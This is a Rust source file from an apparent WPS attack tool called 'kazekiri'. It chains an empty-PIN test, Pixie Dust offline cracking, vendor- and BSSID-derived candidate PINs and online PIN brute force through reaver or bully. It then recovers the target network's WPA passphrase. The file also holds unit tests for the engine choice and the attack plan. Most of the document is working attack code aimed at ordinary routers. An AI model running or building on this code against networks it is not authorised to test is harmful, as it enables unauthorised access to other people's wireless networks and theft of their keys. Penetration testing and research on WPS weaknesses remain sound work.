//! WPS attack types and the cheapest-first plan.

use anyhow::{bail, Result};
use serde::Serialize;

use crate::{pins, process, tools, vendor};

/// How a WPS attack is carried out.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Method {
    /// Test an empty/null PIN (zero-cost, before Pixie).
    EmptyPin,
    /// Offline Pixie Dust: collect M1-M3, crack the PIN via pixiewps.
    Pixie,
    /// Computed candidate PINs from the BSSID (vendor-prioritised).
    CandidatePin,
    /// Online PIN: prove a PIN (or brute the 11k space) against the AP.
    OnlinePin,
}

/// The external engine that runs an attack.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Engine {
    Reaver,
    Bully,
}

/// What the available tools can do, probed at runtime.
#[derive(Debug, Clone, Copy, Serialize)]
pub struct Capabilities {
    pub reaver: bool,
    pub reaver_pixie: bool,
    pub bully: bool,
}

/// Target plus knobs for one run. Fully AP-agnostic: the target is whatever
/// `bssid`/`channel` name, never a built-in default.
#[derive(Debug, Clone)]
pub struct WpsConfig {
    /// Attacker interface, already in monitor mode (e.g. "mon0").
    pub iface: String,
    /// Target BSSID.
    pub bssid: String,
    /// Target channel; `None` lets the engine discover it.
    pub channel: Option<u32>,
    /// Known or partial PIN for the online attack; `None` brutes.
    pub pin: Option<String>,
    /// Try Pixie Dust before the online PIN.
    pub pixie: bool,
    /// Stop once the PIN is recovered, even without the PSK. Default is full
    /// recovery: if a method returns a PIN but no PSK (some reaver builds do
    /// after `reaver -K`), run one more known-PIN exchange to read the PSK.
    pub pin_only: bool,
    /// Force the bully engine even if reaver is available.
    pub force_bully: bool,
    /// Skip the computed-candidate-PIN phase.
    pub no_pin_prediction: bool,
    /// Cap the number of candidate PINs tested (important against locking APs).
    pub pin_limit: Option<u32>,
    /// Target SSID (if known); enables tier 4 SSID-pattern PIN matching.
    pub essid: Option<String>,
    /// Vendor name override; enables tier 5 vendor-specific PINs. Falls back
    /// to OUI lookup if `None`.
    pub vendor: Option<String>,
    /// Model string (e.g. from WSC probe); enables tier 1 model-exact PINs.
    pub model: Option<String>,
}

/// Result of an attack (or of the whole run).
#[derive(Debug, Clone, Default, Serialize)]
pub struct Outcome {
    pub bssid: Option<String>,
    pub essid: Option<String>,
    pub method: Option<Method>,
    pub engine: Option<Engine>,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub locked: bool,
    pub success: bool,
}

/// Pick the engine for this run (capability routing).
pub fn choose_engine(cfg: &WpsConfig, caps: &Capabilities) -> Result<Engine> {
    if cfg.force_bully {
        if caps.bully {
            return Ok(Engine::Bully);
        }
        bail!("bully requested (--bully) but it is not on PATH");
    }
    if caps.reaver {
        return Ok(Engine::Reaver);
    }
    if caps.bully {
        return Ok(Engine::Bully);
    }
    bail!("neither reaver nor bully found on PATH");
}

/// Build the cheapest-first method order for this run.
/// The candidate-PIN phase is a sub-loop inside `run()`, represented here as a
/// single `CandidatePin` entry so explain_plan can show it.
pub fn plan(cfg: &WpsConfig, engine: Engine, caps: &Capabilities) -> Vec<Method> {
    let pixie_ok = match engine {
        Engine::Reaver => caps.reaver_pixie,
        Engine::Bully => true, // bully -d always offers Pixie Dust
    };
    let mut methods = Vec::new();
    methods.push(Method::EmptyPin);
    if cfg.pixie && pixie_ok {
        methods.push(Method::Pixie);
    }
    if !cfg.no_pin_prediction {
        methods.push(Method::CandidatePin);
    }
    methods.push(Method::OnlinePin);
    methods
}

/// Probe capabilities, route the engine, run the plan cheapest-first, and stop
/// on the first success. Spawns the external tools, so this is exercised by
/// end-to-end runs rather than unit tests (the argv builders and scrapers it
/// calls are unit-tested).
pub fn run(cfg: &WpsConfig) -> Result<Outcome> {
    let caps = tools::capabilities();
    let engine = choose_engine(cfg, &caps)?;
    let methods = plan(cfg, engine, &caps);

    let mut outcome = Outcome {
        bssid: Some(cfg.bssid.clone()),
        engine: Some(engine),
        ..Default::default()
    };

    for method in methods {
        match method {
            Method::CandidatePin => {
                // Sub-loop: test computed candidates one by one.
                if run_candidate_phase(cfg, engine, &mut outcome)? {
                    break;
                }
                continue;
            }
            Method::EmptyPin | Method::Pixie | Method::OnlinePin => {}
        }

        let (bin, args) = match engine {
            Engine::Reaver => ("reaver", tools::reaver::argv(cfg, method)),
            Engine::Bully => ("bully", tools::bully::argv(cfg, method)),
        };
        eprintln!(
            "[kazekiri] {engine:?} / {method:?}: {bin} {}",
            args.join(" ")
        );

        let text = process::run_streaming(bin, &args)?;
        let parsed = match engine {
            Engine::Reaver => tools::reaver::parse(&text),
            Engine::Bully => tools::bully::parse(&text),
        };

        outcome.method = Some(method);
        if parsed.essid.is_some() {
            outcome.essid = parsed.essid;
        }
        if parsed.pin.is_some() {
            outcome.pin = parsed.pin;
        }
        if parsed.psk.is_some() {
            outcome.psk = parsed.psk;
        }
        outcome.locked = outcome.locked || parsed.locked;
        if parsed.success {
            outcome.success = true;
            break;
        }
    }

    // Full recovery: a method may hand back a PIN but no PSK (some reaver
    // builds stop at the PIN after `reaver -K`). Unless pin_only, run one
    // known-PIN exchange to read the PSK.
    if !cfg.pin_only {
        if let Some(pin) = outcome.pin.clone() {
            if outcome.psk.is_none() {
                let parsed = fetch_psk(cfg, engine, &pin)?;
                if parsed.essid.is_some() {
                    outcome.essid = parsed.essid;
                }
                if parsed.psk.is_some() {
                    outcome.psk = parsed.psk;
                }
                outcome.locked = outcome.locked || parsed.locked;
            }
        }
    }

    Ok(outcome)
}

/// Fetch the PSK for an already-recovered PIN with one known-PIN exchange.
/// Used when a method (e.g. Pixie Dust) returned a PIN but no PSK.
fn fetch_psk(cfg: &WpsConfig, engine: Engine, pin: &str) -> Result<Outcome> {
    let (bin, args) = match engine {
        Engine::Reaver => ("reaver", tools::reaver::argv_candidate(cfg, pin)),
        Engine::Bully => ("bully", tools::bully::argv_candidate(cfg, pin)),
    };
    eprintln!(
        "[kazekiri] recovered PIN {pin}, fetching PSK: {bin} {}",
        args.join(" ")
    );
    let text = process::run_streaming(bin, &args)?;
    Ok(match engine {
        Engine::Reaver => tools::reaver::parse(&text),
        Engine::Bully => tools::bully::parse(&text),
    })
}

/// Run the computed-candidate-PIN sub-phase via reaver single-attempt runs.
/// Returns `true` if a PIN succeeded (caller should stop).
fn run_candidate_phase(cfg: &WpsConfig, engine: Engine, outcome: &mut Outcome) -> Result<bool> {
    // Use wifit3 6-tier ordering when context is available; fall back to the
    // WPSPin suggest table + vendor reorder when it isn't.
    let mut candidates = pins::generate_tiered(
        &cfg.bssid,
        cfg.essid.as_deref(),
        cfg.vendor.as_deref(),
        cfg.model.as_deref(),
    );

    if candidates.is_empty() {
        // Tiered returned nothing — fall back to old path.
        candidates = pins::generate_suggested(&cfg.bssid);
        if candidates.is_empty() {
            candidates = pins::generate_all(&cfg.bssid);
        }
        // Vendor-based reordering for the fallback path.
        if let Some((_, bytes)) = pins::parse_bssid(&cfg.bssid) {
            let oui = [bytes[0], bytes[1], bytes[2]];
            let vend = vendor::lookup(&oui);
            vendor::reorder_by_vendor(&mut candidates, vend);
        }
    }

    if candidates.is_empty() {
        return Ok(false);
    }

    let limit = cfg.pin_limit.map_or(candidates.len(), |n| n as usize);

    for cand in candidates.iter().take(limit) {
        // Skip empty PIN here — it was already tested as Method::EmptyPin.
        if cand.pin.is_empty() {
            continue;
        }

        let args = match engine {
            Engine::Reaver => tools::reaver::argv_candidate(cfg, &cand.pin),
            Engine::Bully => tools::bully::argv_candidate(cfg, &cand.pin),
        };
        let bin = match engine {
            Engine::Reaver => "reaver",
            Engine::Bully => "bully",
        };
        eprintln!(
            "[kazekiri] candidate {} ({}): {} {}",
            cand.pin,
            cand.source,
            bin,
            args.join(" ")
        );

        let text = process::run_streaming(bin, &args)?;
        let parsed = match engine {
            Engine::Reaver => tools::reaver::parse(&text),
            Engine::Bully => tools::bully::parse(&text),
        };

        outcome.method = Some(Method::CandidatePin);
        if parsed.essid.is_some() {
            outcome.essid.clone_from(&parsed.essid);
        }
        if parsed.pin.is_some() {
            outcome.pin.clone_from(&parsed.pin);
        }
        if parsed.psk.is_some() {
            outcome.psk.clone_from(&parsed.psk);
        }
        if parsed.locked {
            outcome.locked = true;
            eprintln!("[kazekiri] AP locked during candidate phase, backing off");
            return Ok(false);
        }
        if parsed.success {
            outcome.success = true;
            return Ok(true);
        }
    }
    Ok(false)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cfg(pixie: bool, force_bully: bool) -> WpsConfig {
        WpsConfig {
            iface: "mon0".into(),
            bssid: "12:34:56:78:9A:BC".into(), // sanitizer:allow (fake test BSSID)
            channel: Some(1),
            pin: None,
            pixie,
            pin_only: false,
            force_bully,
            no_pin_prediction: false,
            pin_limit: None,
            essid: None,
            vendor: None,
            model: None,
        }
    }

    #[test]
    fn engine_prefers_reaver_then_falls_back() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: true,
        };
        assert_eq!(
            choose_engine(&cfg(false, false), &caps).unwrap(),
            Engine::Reaver
        );

        let caps = Capabilities {
            reaver: false,
            reaver_pixie: false,
            bully: true,
        };
        assert_eq!(
            choose_engine(&cfg(false, false), &caps).unwrap(),
            Engine::Bully
        );

        let caps = Capabilities {
            reaver: false,
            reaver_pixie: false,
            bully: false,
        };
        assert!(choose_engine(&cfg(false, false), &caps).is_err());
    }

    #[test]
    fn force_bully_requires_bully() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: false,
        };
        assert!(choose_engine(&cfg(false, true), &caps).is_err());
    }

    #[test]
    fn plan_full_chain() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: false,
        };
        assert_eq!(
            plan(&cfg(true, false), Engine::Reaver, &caps),
            vec![
                Method::EmptyPin,
                Method::Pixie,
                Method::CandidatePin,
                Method::OnlinePin,
            ]
        );
    }

    #[test]
    fn plan_skips_pixie_when_reaver_lacks_it() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: false,
            bully: false,
        };
        assert_eq!(
            plan(&cfg(true, false), Engine::Reaver, &caps),
            vec![Method::EmptyPin, Method::CandidatePin, Method::OnlinePin]
        );
    }

    #[test]
    fn plan_skips_candidates_when_disabled() {
        let caps = Capabilities {
            reaver: true,
            reaver_pixie: true,
            bully: false,
        };
        let mut c = cfg(true, false);
        c.no_pin_prediction = true;
        assert_eq!(
            plan(&c, Engine::Reaver, &caps),
            vec![Method::EmptyPin, Method::Pixie, Method::OnlinePin]
        );
    }
}
